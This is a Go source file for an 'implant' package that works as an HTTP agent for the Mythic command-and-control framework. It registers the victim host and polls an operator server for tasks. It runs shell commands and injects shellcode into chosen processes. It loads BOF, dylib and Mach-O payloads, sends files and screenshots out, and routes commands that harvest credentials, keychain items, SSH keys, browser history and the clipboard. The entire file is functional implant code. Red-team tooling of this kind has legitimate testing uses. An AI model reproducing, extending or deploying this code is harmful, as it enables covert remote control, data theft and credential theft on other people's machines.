package implant

import (
	"bytes"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	neturl "net/url"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"time"

	"rangoon/internal/config"
	"rangoon/internal/mythiccrypto"
	"rangoon/internal/protocol"
)

type mythicCheckinRequest struct {
	Action       string   `json:"action"`
	UUID         string   `json:"uuid"`
	IPs          []string `json:"ips,omitempty"`
	OS           string   `json:"os,omitempty"`
	User         string   `json:"user,omitempty"`
	Host         string   `json:"host,omitempty"`
	PID          int      `json:"pid,omitempty"`
	Architecture string   `json:"architecture,omitempty"`
	Domain       string   `json:"domain,omitempty"`
	Integrity    int      `json:"integrity_level,omitempty"`
	ProcessName  string   `json:"process_name,omitempty"`
}

type mythicCheckinResponse struct {
	Action string `json:"action"`
	ID     string `json:"id"`
	Status string `json:"status"`
	Error  string `json:"error,omitempty"`
}

type mythicGetTaskingRequest struct {
	Action      string           `json:"action"`
	TaskingSize int              `json:"tasking_size"`
	Responses   []mythicResponse `json:"responses,omitempty"`
}

type mythicGetTaskingResponse struct {
	Action string       `json:"action"`
	Tasks  []mythicTask `json:"tasks"`
	Status string       `json:"status,omitempty"`
	Error  string       `json:"error,omitempty"`
}

type mythicTask struct {
	ID         string `json:"id"`
	Command    string `json:"command"`
	Parameters string `json:"parameters"`
}

type mythicResponse struct {
	TaskID     string                `json:"task_id"`
	UserOutput string                `json:"user_output,omitempty"`
	Stdout     string                `json:"stdout,omitempty"`
	Stderr     string                `json:"stderr,omitempty"`
	Status     string                `json:"status,omitempty"`
	Completed  *bool                 `json:"completed,omitempty"`
	Upload     *mythicUploadRequest  `json:"upload,omitempty"`
	Download   *mythicDownloadUpdate `json:"download,omitempty"`
}

// mythicUploadRequest asks Mythic to send a chunk of an operator-side
// file to the agent (file_id comes from a File-typed task parameter).
// Chunks start at 1.
type mythicUploadRequest struct {
	FileID    string `json:"file_id"`
	ChunkNum  int    `json:"chunk_num"`
	ChunkSize int    `json:"chunk_size,omitempty"`
}

// mythicUploadChunk is one chunk served back inside the post_response
// reply. ChunkData is base64 (Go's []byte JSON encoding on the server).
type mythicUploadChunk struct {
	TaskID      string `json:"task_id"`
	Status      string `json:"status"`
	Error       string `json:"error,omitempty"`
	FileID      string `json:"file_id"`
	TotalChunks int    `json:"total_chunks"`
	ChunkNum    int    `json:"chunk_num"`
	ChunkData   string `json:"chunk_data"`
}

type mythicPostResponseReply struct {
	Action    string              `json:"action"`
	Responses []mythicUploadChunk `json:"responses"`
}

// mythicDownloadUpdate transfers a file from the agent to Mythic in two
// stages: register (TotalChunks + name) to obtain a file_id, then one
// entry per chunk with ChunkData base64.
type mythicDownloadUpdate struct {
	TotalChunks  int    `json:"total_chunks,omitempty"`
	ChunkSize    int    `json:"chunk_size,omitempty"`
	ChunkData    string `json:"chunk_data,omitempty"`
	ChunkNum     int    `json:"chunk_num,omitempty"`
	FullPath     string `json:"full_path,omitempty"`
	FileName     string `json:"filename,omitempty"`
	FileID       string `json:"file_id,omitempty"`
	Host         string `json:"host,omitempty"`
	IsScreenshot bool   `json:"is_screenshot,omitempty"`
}

func (a *agent) runMythicHTTP() error {
	payloadUUID := strings.TrimSpace(config.MythicPayloadUUID)
	if payloadUUID == "" {
		return fmt.Errorf("mythic-http requires config.MythicPayloadUUID; build with -payload-uuid")
	}
	key, err := mythicConfiguredKey()
	if err != nil {
		return err
	}
	a.mythicKey = key

	callbackUUID, err := a.mythicCheckin(payloadUUID)
	if err != nil {
		return fmt.Errorf("mythic checkin: %w", err)
	}
	a.sid = callbackUUID

	var pending []mythicResponse
	for {
		tasks, err := a.mythicGetTasking(callbackUUID, pending)
		if err != nil {
			time.Sleep(a.currentSleep())
			continue
		}
		pending = nil
		for _, task := range tasks {
			if task.Command == "die" || task.Command == "exit" {
				pending = append(pending, mythicTaskDone(task.ID, "exiting"))
				_, _ = a.mythicGetTasking(callbackUUID, pending)
				return nil
			}
			// file-dependent commands run their own sub-exchanges
			if handled, resp := a.mythicHandleFileTask(callbackUUID, task); handled {
				pending = append(pending, resp)
				continue
			}
			rangoonTask, err := rangoonTaskFromMythic(task)
			if err != nil {
				resp := mythicTaskDone(task.ID, err.Error())
				resp.Status = "error"
				resp.Stderr = err.Error()
				pending = append(pending, resp)
				continue
			}
			pending = append(pending, mythicResponseFromRangoon(Execute(rangoonTask, a)))
		}
		a.sleepFor()
	}
}

func mythicTaskDone(taskID, output string) mythicResponse {
	done := true
	return mythicResponse{
		TaskID:     taskID,
		UserOutput: output,
		Stdout:     output,
		Status:     "success",
		Completed:  &done,
	}
}

func mythicTaskError(taskID, msg string) mythicResponse {
	done := true
	return mythicResponse{
		TaskID:     taskID,
		UserOutput: msg,
		Stderr:     msg,
		Status:     "error",
		Completed:  &done,
	}
}

// mythicFileChunkSize matches Mythic's default chunk size for file
// transfers (512000 bytes).
const mythicFileChunkSize = 512000

// mythicFetchFile pulls an operator-provided file from Mythic chunk by
// chunk. fileID comes from a File-typed task parameter.
func (a *agent) mythicFetchFile(callbackUUID, taskID, fileID string) ([]byte, error) {
	var buf bytes.Buffer
	for chunkNum := 1; ; chunkNum++ {
		req := mythicGetTaskingRequest{
			Action: "post_response",
			Responses: []mythicResponse{{
				TaskID: taskID,
				Upload: &mythicUploadRequest{
					FileID:    fileID,
					ChunkNum:  chunkNum,
					ChunkSize: mythicFileChunkSize,
				},
			}},
		}
		var reply mythicPostResponseReply
		if err := a.mythicPost(callbackUUID, req, &reply); err != nil {
			return nil, fmt.Errorf("fetch file chunk %d: %w", chunkNum, err)
		}
		var chunk *mythicUploadChunk
		for i := range reply.Responses {
			if reply.Responses[i].TaskID == taskID {
				chunk = &reply.Responses[i]
				break
			}
		}
		if chunk == nil {
			return nil, fmt.Errorf("fetch file chunk %d: no response entry", chunkNum)
		}
		if chunk.Status == "error" || chunk.Error != "" {
			return nil, fmt.Errorf("fetch file chunk %d: %s", chunkNum, chunk.Error)
		}
		data, err := base64.StdEncoding.DecodeString(chunk.ChunkData)
		if err != nil {
			return nil, fmt.Errorf("fetch file chunk %d: %w", chunkNum, err)
		}
		buf.Write(data)
		if chunk.TotalChunks == 0 || chunkNum >= chunk.TotalChunks {
			return buf.Bytes(), nil
		}
	}
}

// mythicSendFile pushes a file from the agent to Mythic: stage one
// registers the transfer and returns a file_id, stage two sends chunks.
func (a *agent) mythicSendFile(callbackUUID, taskID, fullPath, filename string, data []byte, isScreenshot bool) error {
	total := (len(data) + mythicFileChunkSize - 1) / mythicFileChunkSize
	if total == 0 {
		total = 1
	}
	req := mythicGetTaskingRequest{
		Action: "post_response",
		Responses: []mythicResponse{{
			TaskID: taskID,
			Download: &mythicDownloadUpdate{
				TotalChunks:  total,
				FullPath:     fullPath,
				FileName:     filename,
				IsScreenshot: isScreenshot,
			},
		}},
	}
	var reply mythicPostResponseReply
	if err := a.mythicPost(callbackUUID, req, &reply); err != nil {
		return fmt.Errorf("register file: %w", err)
	}
	fileID := ""
	for i := range reply.Responses {
		if reply.Responses[i].TaskID == taskID {
			if reply.Responses[i].Status == "error" {
				return fmt.Errorf("register file: %s", reply.Responses[i].Error)
			}
			fileID = reply.Responses[i].FileID
			break
		}
	}
	if fileID == "" {
		return fmt.Errorf("register file: no file_id in reply")
	}
	for i := 0; i < total; i++ {
		end := (i + 1) * mythicFileChunkSize
		if end > len(data) {
			end = len(data)
		}
		chunkReq := mythicGetTaskingRequest{
			Action: "post_response",
			Responses: []mythicResponse{{
				TaskID: taskID,
				Download: &mythicDownloadUpdate{
					FileID:       fileID,
					ChunkNum:     i + 1,
					ChunkSize:    mythicFileChunkSize,
					ChunkData:    base64.StdEncoding.EncodeToString(data[i*mythicFileChunkSize : end]),
					FullPath:     fullPath,
					IsScreenshot: isScreenshot,
				},
			}},
		}
		var chunkReply mythicPostResponseReply
		if err := a.mythicPost(callbackUUID, chunkReq, &chunkReply); err != nil {
			return fmt.Errorf("send chunk %d: %w", i+1, err)
		}
	}
	return nil
}

// mythicHandleFileTask executes the commands that depend on the Mythic
// file API. It reports handled=false for everything else.
func (a *agent) mythicHandleFileTask(callbackUUID string, task mythicTask) (bool, mythicResponse) {
	params := map[string]any{}
	if raw := strings.TrimSpace(task.Parameters); raw != "" && strings.HasPrefix(raw, "{") {
		_ = json.Unmarshal([]byte(raw), &params)
	}
	fileID := mythicFileParam(params)
	args := stringParam(params, "arguments")

	switch task.Command {
	case "upload":
		if fileID == "" {
			return true, mythicTaskError(task.ID, "upload requires a file")
		}
		path := stringParam(params, "path")
		if path == "" {
			return true, mythicTaskError(task.ID, "upload requires a remote path")
		}
		data, err := a.mythicFetchFile(callbackUUID, task.ID, fileID)
		if err != nil {
			return true, mythicTaskError(task.ID, err.Error())
		}
		res := Execute(protocol.Task{ID: task.ID, Cmd: "write",
			Args: []string{path, base64.StdEncoding.EncodeToString(data)}}, a)
		if res.Error != "" {
			return true, mythicTaskError(task.ID, res.Error)
		}
		return true, mythicTaskDone(task.ID, fmt.Sprintf("uploaded %d bytes to %s", len(data), path))

	case "download":
		path := stringParam(params, "path")
		if path == "" {
			return true, mythicTaskError(task.ID, "download requires a path")
		}
		data, err := os.ReadFile(path)
		if err != nil {
			return true, mythicTaskError(task.ID, err.Error())
		}
		if err := a.mythicSendFile(callbackUUID, task.ID, path, filepath.Base(path), data, false); err != nil {
			return true, mythicTaskError(task.ID, err.Error())
		}
		return true, mythicTaskDone(task.ID, fmt.Sprintf("downloaded %d bytes from %s", len(data), path))

	case "screenshot":
		res := Execute(protocol.Task{ID: task.ID, Cmd: "screenshot"}, a)
		if res.Error != "" {
			return true, mythicTaskError(task.ID, res.Error)
		}
		png, err := base64.StdEncoding.DecodeString(strings.TrimSpace(res.Data))
		if err != nil {
			return true, mythicTaskError(task.ID, "decode screenshot: "+err.Error())
		}
		name := fmt.Sprintf("screenshot_%d.png", time.Now().Unix())
		if err := a.mythicSendFile(callbackUUID, task.ID, name, name, png, true); err != nil {
			return true, mythicTaskError(task.ID, err.Error())
		}
		return true, mythicTaskDone(task.ID, fmt.Sprintf("captured %d byte screenshot", len(png)))

	case "bof", "macho":
		if fileID == "" {
			return true, mythicTaskError(task.ID, task.Command+" requires a file")
		}
		data, err := a.mythicFetchFile(callbackUUID, task.ID, fileID)
		if err != nil {
			return true, mythicTaskError(task.ID, err.Error())
		}
		payloadB64 := base64.StdEncoding.EncodeToString(data)
		cmdArgs := []string{payloadB64}
		if task.Command == "bof" {
			cmdArgs = append(cmdArgs, base64.StdEncoding.EncodeToString([]byte(args)))
		} else if args != "" {
			cmdArgs = append(cmdArgs, strings.Fields(args)...)
		}
		res := Execute(protocol.Task{ID: task.ID, Cmd: task.Command, Args: cmdArgs}, a)
		return true, mythicResponseFromRangoon(res)

	case "wasm":
		if fileID == "" {
			return true, mythicTaskError(task.ID, "wasm requires a file")
		}
		data, err := a.mythicFetchFile(callbackUUID, task.ID, fileID)
		if err != nil {
			return true, mythicTaskError(task.ID, err.Error())
		}
		cmdArgs := append([]string{base64.StdEncoding.EncodeToString(data)}, strings.Fields(args)...)
		res := Execute(protocol.Task{ID: task.ID, Cmd: "wasm", Args: cmdArgs}, a)
		return true, mythicResponseFromRangoon(res)

	case "dylib":
		if fileID == "" {
			return true, mythicTaskError(task.ID, "dylib requires a file")
		}
		data, err := a.mythicFetchFile(callbackUUID, task.ID, fileID)
		if err != nil {
			return true, mythicTaskError(task.ID, err.Error())
		}
		res := Execute(protocol.Task{ID: task.ID, Cmd: "dylib",
			Args: []string{base64.StdEncoding.EncodeToString(data)}}, a)
		return true, mythicResponseFromRangoon(res)

	case "rinject":
		pid := stringParam(params, "pid")
		hexshell := stringParam(params, "hexshell")
		if fileID != "" {
			data, err := a.mythicFetchFile(callbackUUID, task.ID, fileID)
			if err != nil {
				return true, mythicTaskError(task.ID, err.Error())
			}
			hexshell = hex.EncodeToString(data)
		}
		if pid == "" || hexshell == "" {
			return true, mythicTaskError(task.ID, "rinject requires a pid and a file or hex shellcode")
		}
		if !strings.HasPrefix(hexshell, "hex:") {
			hexshell = "hex:" + hexshell
		}
		res := Execute(protocol.Task{ID: task.ID, Cmd: "rinject",
			Args: []string{pid, hexshell}}, a)
		return true, mythicResponseFromRangoon(res)
	}
	return false, mythicResponse{}
}

// mythicFileParam extracts the agent_file_id from a File-typed task
// parameter. Mythic may deliver it as a plain UUID string or wrapped in
// a {"file_id"/"agent_file_id": ...} object.
func mythicFileParam(params map[string]any) string {
	v, ok := params["file"]
	if !ok || v == nil {
		return ""
	}
	switch t := v.(type) {
	case string:
		return strings.TrimSpace(t)
	case map[string]any:
		for _, key := range []string{"agent_file_id", "file_id", "uuid"} {
			if s, ok := t[key].(string); ok && s != "" {
				return s
			}
		}
	}
	return ""
}

func (a *agent) mythicCheckin(payloadUUID string) (string, error) {
	meta := collectMeta(a)
	pid, _ := strconv.Atoi(meta.PID)
	req := mythicCheckinRequest{
		Action:       "checkin",
		UUID:         payloadUUID,
		IPs:          splitMetaAddrs(meta.Addrs),
		OS:           meta.OS,
		User:         meta.Username,
		Host:         meta.Hostname,
		PID:          pid,
		Architecture: mythicArch(meta.Arch),
		Integrity:    mythicIntegrityLevel(),
		ProcessName:  os.Args[0],
	}

	var resp mythicCheckinResponse
	if err := a.mythicPost(payloadUUID, req, &resp); err != nil {
		return "", err
	}
	if resp.Status != "" && resp.Status != "success" {
		if resp.Error != "" {
			return "", fmt.Errorf("%s: %s", resp.Status, resp.Error)
		}
		return "", fmt.Errorf("status %q", resp.Status)
	}
	if resp.ID == "" {
		return "", fmt.Errorf("checkin response missing callback id")
	}
	return resp.ID, nil
}

func (a *agent) mythicGetTasking(callbackUUID string, responses []mythicResponse) ([]mythicTask, error) {
	req := mythicGetTaskingRequest{
		Action:      "get_tasking",
		TaskingSize: -1,
		Responses:   responses,
	}
	var resp mythicGetTaskingResponse
	if err := a.mythicPost(callbackUUID, req, &resp); err != nil {
		return nil, err
	}
	if resp.Status != "" && resp.Status != "success" {
		if resp.Error != "" {
			return nil, fmt.Errorf("%s: %s", resp.Status, resp.Error)
		}
		return nil, fmt.Errorf("status %q", resp.Status)
	}
	return resp.Tasks, nil
}

func (a *agent) mythicPost(outerUUID string, msg any, out any) error {
	body, err := mythicPack(outerUUID, msg, a.mythicKey)
	if err != nil {
		return err
	}
	req, err := http.NewRequest(http.MethodPost, mythicEndpoint(a.url), bytes.NewReader(body))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "text/plain")
	dressRequest(req)

	resp, err := a.client.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return fmt.Errorf("HTTP %d", resp.StatusCode)
	}
	respBody, err := io.ReadAll(resp.Body)
	if err != nil {
		return err
	}
	_, err = mythicUnpack(respBody, out, a.mythicKey)
	return err
}

// mythicConfiguredKey parses the build-time crypto settings. A nil key
// with a nil error means plaintext MVP mode.
func mythicConfiguredKey() ([]byte, error) {
	switch ct := strings.ToLower(strings.TrimSpace(config.MythicCryptoType)); ct {
	case "", "none":
		return nil, nil
	case "aes256_hmac":
		return mythiccrypto.ParseKey(config.MythicEncKey)
	default:
		return nil, fmt.Errorf("mythic-http: unsupported crypto type %q (want none or aes256_hmac)", config.MythicCryptoType)
	}
}

// mythicPack builds a request body for the configured crypto mode:
// plaintext MVP (no key) or Mythic aes256_hmac (UUID + sealed blob).
func mythicPack(outerUUID string, msg any, key []byte) ([]byte, error) {
	if key == nil {
		return mythicPackPlaintext(outerUUID, msg)
	}
	j, err := json.Marshal(msg)
	if err != nil {
		return nil, err
	}
	body, err := mythiccrypto.SealMessage(outerUUID, key, j)
	if err != nil {
		return nil, err
	}
	return []byte(body), nil
}

// mythicUnpack is the response side of mythicPack.
func mythicUnpack(body []byte, out any, key []byte) (string, error) {
	if key == nil {
		return mythicUnpackPlaintext(body, out)
	}
	prefix, msg, err := mythiccrypto.OpenMessage(key, string(body))
	if err != nil {
		return "", err
	}
	if err := json.Unmarshal(msg, out); err != nil {
		return "", err
	}
	return prefix, nil
}

func mythicPackPlaintext(outerUUID string, msg any) ([]byte, error) {
	outerUUID = strings.TrimSpace(outerUUID)
	if len(outerUUID) != 36 {
		return nil, fmt.Errorf("Mythic UUID must be 36 characters, got %d", len(outerUUID))
	}
	j, err := json.Marshal(msg)
	if err != nil {
		return nil, err
	}
	raw := append([]byte(outerUUID), j...)
	out := make([]byte, base64.StdEncoding.EncodedLen(len(raw)))
	base64.StdEncoding.Encode(out, raw)
	return out, nil
}

func mythicUnpackPlaintext(body []byte, out any) (string, error) {
	body = bytes.TrimSpace(body)
	raw := make([]byte, base64.StdEncoding.DecodedLen(len(body)))
	n, err := base64.StdEncoding.Decode(raw, body)
	if err != nil {
		return "", err
	}
	raw = raw[:n]
	if len(raw) < 36 {
		return "", fmt.Errorf("Mythic response shorter than UUID prefix")
	}
	outerUUID := string(raw[:36])
	if err := json.Unmarshal(raw[36:], out); err != nil {
		return "", err
	}
	return outerUUID, nil
}

func mythicEndpoint(rawURL string) string {
	parsed, err := neturl.Parse(rawURL)
	if err != nil {
		return strings.TrimRight(rawURL, "/") + "/agent_message"
	}
	if parsed.Path == "" || parsed.Path == "/" {
		parsed.Path = "/agent_message"
	}
	return parsed.String()
}

func rangoonTaskFromMythic(task mythicTask) (protocol.Task, error) {
	args, err := rangoonArgsFromMythic(task.Command, task.Parameters)
	if err != nil {
		return protocol.Task{}, err
	}
	cmd := strings.ToLower(strings.TrimSpace(task.Command))
	if alias, ok := mythicCommandAlias[cmd]; ok {
		cmd = alias
	}
	return protocol.Task{ID: task.ID, Cmd: cmd, Args: args}, nil
}

// mythicCommandAlias maps Mythic command names to different native
// Rangoon commands where the semantics differ.
var mythicCommandAlias = map[string]string{
	// Rangoon's read returns base64 for transfers; Mythic cat displays
	// file contents, so route it through the shell instead.
	"cat": "shell",
}

func rangoonArgsFromMythic(command string, rawParams string) ([]string, error) {
	rawParams = strings.TrimSpace(rawParams)
	if rawParams == "" || rawParams == "{}" {
		if command == "ls" {
			return []string{"."}, nil
		}
		return nil, nil
	}

	var params map[string]any
	if strings.HasPrefix(rawParams, "{") {
		if err := json.Unmarshal([]byte(rawParams), &params); err != nil {
			return nil, fmt.Errorf("parse %s parameters: %w", command, err)
		}
	} else {
		params = map[string]any{"raw": rawParams}
	}

	switch command {
	case "info", "sysinfo", "pwd", "whoami", "ps", "exit", "env", "netstat", "interfaces",
		"routes", "disk_usage", "defenses", "creds", "rspawn", "tcc", "keychain",
		"ps_net", "privesc", "persist_list", "wifi", "browser_history", "id_rsa",
		"clipboard", "clipboard_watch":
		return nil, nil
	case "cat", "ls":
		path := stringParam(params, "path")
		if path == "" {
			path = stringParam(params, "raw")
		}
		if path == "" {
			path = "."
		}
		if command == "cat" {
			return []string{"cat", path}, nil
		}
		return []string{path}, nil
	case "cd":
		path := stringParam(params, "path")
		if path == "" {
			path = stringParam(params, "raw")
		}
		if path == "" {
			return nil, fmt.Errorf("cd requires path")
		}
		return []string{path}, nil
	case "rm":
		path := stringParam(params, "path")
		if path == "" {
			path = stringParam(params, "raw")
		}
		if path == "" {
			return nil, fmt.Errorf("rm requires path")
		}
		return []string{path}, nil
	case "find":
		path := stringParam(params, "path")
		if path == "" {
			path = "."
		}
		args := []string{path}
		if pattern := stringParam(params, "pattern"); pattern != "" {
			args = append(args, pattern)
		}
		return args, nil
	case "service_status":
		name := stringParam(params, "name")
		if name == "" {
			name = stringParam(params, "raw")
		}
		if name == "" {
			return nil, fmt.Errorf("service_status requires a service name")
		}
		return []string{name}, nil
	case "keychain_find":
		service := stringParam(params, "service")
		if service == "" {
			service = stringParam(params, "name")
		}
		if service == "" {
			service = stringParam(params, "raw")
		}
		if service == "" {
			return nil, fmt.Errorf("keychain_find requires a service name")
		}
		return []string{service}, nil
	case "spotlight":
		query := stringParam(params, "query")
		if query == "" {
			query = stringParam(params, "raw")
		}
		if query == "" {
			return nil, fmt.Errorf("spotlight requires a query")
		}
		return []string{query}, nil
	case "shell":
		line := stringParam(params, "command_line")
		if line == "" {
			line = stringParam(params, "raw")
		}
		if line == "" {
			return nil, fmt.Errorf("shell requires a command line")
		}
		return []string{line}, nil
	case "exec":
		program := stringParam(params, "program")
		if program == "" {
			return nil, fmt.Errorf("exec requires a program")
		}
		args := []string{program}
		if rest := stringParam(params, "arguments"); rest != "" {
			args = append(args, strings.Fields(rest)...)
		}
		return args, nil
	case "portscan":
		host := stringParam(params, "host")
		if host == "" {
			return nil, fmt.Errorf("portscan requires a host")
		}
		ports := stringParam(params, "ports")
		args := []string{host}
		if ports != "" {
			args = append(args, strings.FieldsFunc(ports, func(r rune) bool {
				return r == ',' || r == ' '
			})...)
		}
		return args, nil
	case "rportfwd":
		port := stringParam(params, "port")
		host := stringParam(params, "host")
		dport := stringParam(params, "dport")
		if port == "" || host == "" || dport == "" {
			return nil, fmt.Errorf("rportfwd requires port, host and dport")
		}
		return []string{port, host, dport}, nil
	case "link_tcp":
		port := stringParam(params, "port")
		if port == "" {
			return nil, fmt.Errorf("link_tcp requires a port")
		}
		return []string{port}, nil
	case "rspawnto":
		path := stringParam(params, "path")
		if path == "" {
			path = stringParam(params, "program")
		}
		if path == "" {
			return nil, fmt.Errorf("rspawnto requires an executable path")
		}
		args := []string{path}
		if rest := stringParam(params, "arguments"); rest != "" {
			args = append(args, strings.Fields(rest)...)
		}
		return args, nil
	case "rinject":
		pid := stringParam(params, "pid")
		hex := stringParam(params, "hexshell")
		if pid == "" || hex == "" {
			return nil, fmt.Errorf("rinject requires pid and hexshell (file-based shellcode is not yet supported through Mythic)")
		}
		if !strings.HasPrefix(hex, "hex:") {
			hex = "hex:" + hex
		}
		return []string{pid, hex}, nil
	case "sshexec":
		host := stringParam(params, "host")
		user := stringParam(params, "username")
		key := stringParam(params, "key_path")
		cmd := stringParam(params, "command")
		if host == "" || user == "" || key == "" || cmd == "" {
			return nil, fmt.Errorf("sshexec requires host, username, key_path and command")
		}
		return []string{host, user, key, cmd}, nil
	case "jxa", "osa":
		script := stringParam(params, "script")
		if script == "" {
			script = stringParam(params, "raw")
		}
		if script == "" {
			return nil, fmt.Errorf("%s requires a script", command)
		}
		return []string{script}, nil
	case "askpass":
		return []string{stringParam(params, "text")}, nil
	case "sleep":
		seconds := stringParam(params, "seconds")
		jitter := stringParam(params, "jitter")
		if seconds == "" {
			raw := strings.Fields(stringParam(params, "raw"))
			if len(raw) > 0 {
				seconds = raw[0]
			}
			if len(raw) > 1 {
				jitter = raw[1]
			}
		}
		if seconds == "" {
			return nil, fmt.Errorf("sleep requires seconds")
		}
		if jitter == "" {
			return []string{seconds}, nil
		}
		return []string{seconds, jitter}, nil
	default:
		return nil, fmt.Errorf("unsupported Mythic command: %s", command)
	}
}

func mythicResponseFromRangoon(result protocol.Result) mythicResponse {
	done := true
	resp := mythicResponse{TaskID: result.TaskID, Completed: &done}
	if result.Error != "" {
		resp.Status = "error"
		resp.UserOutput = result.Error
		resp.Stderr = result.Error
		return resp
	}
	resp.Status = "success"
	resp.UserOutput = result.Data
	resp.Stdout = result.Data
	return resp
}

func stringParam(params map[string]any, key string) string {
	v, ok := params[key]
	if !ok || v == nil {
		return ""
	}
	switch t := v.(type) {
	case string:
		return strings.TrimSpace(t)
	case float64:
		if t == float64(int64(t)) {
			return strconv.FormatInt(int64(t), 10)
		}
		return strconv.FormatFloat(t, 'f', -1, 64)
	case bool:
		return strconv.FormatBool(t)
	default:
		return strings.TrimSpace(fmt.Sprint(t))
	}
}

func splitMetaAddrs(raw string) []string {
	var ipv4 []string
	var ipv6 []string
	var linkLocal []string
	var loopback []string
	seen := make(map[string]bool)
	for _, part := range strings.Split(raw, ",") {
		part = metadataIPString(part)
		if part == "" || seen[part] {
			continue
		}
		seen[part] = true

		ipPart := part
		if i := strings.LastIndexByte(ipPart, '%'); i > 0 {
			ipPart = ipPart[:i]
		}
		ip := net.ParseIP(ipPart)
		if ip == nil {
			ipv6 = append(ipv6, part)
			continue
		}
		if ip.IsLoopback() || ip.IsUnspecified() {
			loopback = append(loopback, part)
			continue
		}
		if ip.IsLinkLocalUnicast() || ip.IsLinkLocalMulticast() {
			linkLocal = append(linkLocal, part)
			continue
		}
		if ip.To4() != nil {
			ipv4 = append(ipv4, part)
			continue
		}
		ipv6 = append(ipv6, part)
	}
	out := append(ipv4, ipv6...)
	out = append(out, linkLocal...)
	out = append(out, loopback...)
	return out
}

func mythicArch(arch string) string {
	switch arch {
	case "amd64":
		return "x64"
	case "386":
		return "x86"
	default:
		return arch
	}
}

func mythicIntegrityLevel() int {
	if runtime.GOOS != "windows" && os.Geteuid() == 0 {
		return 4
	}
	return 2
}
